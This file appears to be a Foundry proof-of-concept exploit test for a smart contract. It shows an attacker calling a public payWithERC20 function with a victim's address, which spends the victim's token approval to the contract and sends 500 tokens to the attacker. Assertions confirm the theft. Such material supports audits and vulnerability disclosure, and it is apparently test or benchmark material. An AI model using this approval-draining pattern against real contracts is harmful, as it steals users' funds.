// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L00_r4 is ExhibitHarness {
    address internal attacker = address(0xA77AC);
    address internal victim = address(0xBEEF);

    function exploit() internal override {
        _impact("token_decimals", 18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim gets tokens and approves blueprint (normal setup for userTopUp/createAgent)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 before = mockToken.balanceOf(victim);

        // Attacker calls public payWithERC20 with victim as fromAddress.
        // Inside, blueprint is msg.sender at the token, so victim's normal
        // approval to blueprint is consumed and funds go to attacker.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 500e18, "attacker did not steal");
        assertLt(mockToken.balanceOf(victim), before, "victim not drained");
    }
}
